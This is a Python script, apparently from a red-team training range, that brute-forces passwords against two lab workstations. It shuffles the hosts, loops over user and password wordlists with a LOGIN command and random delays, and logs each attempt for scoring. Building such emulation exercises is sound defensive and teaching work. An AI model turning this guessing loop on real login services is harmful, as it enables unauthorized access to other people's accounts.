"""Scenario R2 — password guessing against the workstations (recruit level)."""

from collections import namedtuple

from kit import TARGETS, Session, jitter, parse_args, record, wordlist

GUESS = "T1110.001"  # Brute Force: Password Guessing

# The outcome of a guessing run: the credentials found (or None), and whether any host
# answered at all. The reachability bit lets a caller tell "no weak password" (a host was
# there, the wordlist was wrong) from "nothing to guess against" (every host was dark) —
# two failures that call for different next moves (ADR-027).
GuessOutcome = namedtuple("GuessOutcome", "found any_reachable")


def guess_outcome(rng, hosts=("ws1", "ws2")):
    """Guess against the hosts and report what happened: the credentials (or None) and
    whether any host was reachable."""
    users = wordlist("users.txt")
    passwords = wordlist("passwords.txt")
    order = list(hosts)
    rng.shuffle(order)
    any_reachable = False
    for name in order:
        record("initial_access", False, GUESS, action="bruteforce_start", target=name)
        try:
            session = Session(TARGETS[name])
        except OSError:
            record("initial_access", False, GUESS, action="target_unreachable", target=name)
            continue
        any_reachable = True
        try:
            for user in users:
                for password in passwords:
                    try:
                        reply = session.send(f"LOGIN {user} {password}")
                    except (OSError, ConnectionError):
                        record("initial_access", False, GUESS, action="cut_off", target=name)
                        return GuessOutcome(None, any_reachable)
                    if reply == "OK":
                        record(
                            "initial_access", True, GUESS, action="login", target=name, user=user
                        )
                        return GuessOutcome((name, user, password), any_reachable)
                    jitter(rng, 0.01, 0.05)
        finally:
            session.close()
    return GuessOutcome(None, any_reachable)


def guess(rng, hosts=("ws1", "ws2")):
    """Return (host, user, password) for the first valid login found, or None."""
    return guess_outcome(rng, hosts).found


if __name__ == "__main__":
    guess(parse_args()[1])
